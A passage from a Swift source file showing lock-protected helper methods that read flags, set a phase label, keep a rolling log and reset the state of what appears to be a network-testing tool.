        lock.lock(); defer { lock.unlock() }
        return running
    }

    private func isAborted() -> Bool {
        lock.lock(); defer { lock.unlock() }
        return abortFlag
    }

    private func setPhase(_ text: String) {
        lock.lock(); phase = text; lock.unlock()
    }

    private func appendLog(_ line: String) {
        lock.lock()
        logLines.append(line)
        if logLines.count > 80 { logLines.removeFirst(logLines.count - 80) }
        lock.unlock()
    }

    private func resetState() {
        lock.lock()
        runID &+= 1
        abortFlag = false
        lanes = []
        nodes = []
        handshakeHost = ""
        hubTargets = []
        plannedProtocol = -1
        perNode = [:]
        srvLines = []
        logLines = []
        startDate = Date()
        frozenElapsed = nil
        deadline = nil
        finishedAt = nil
        running = false
        phase = "空闲"
        lock.unlock()
    }
}
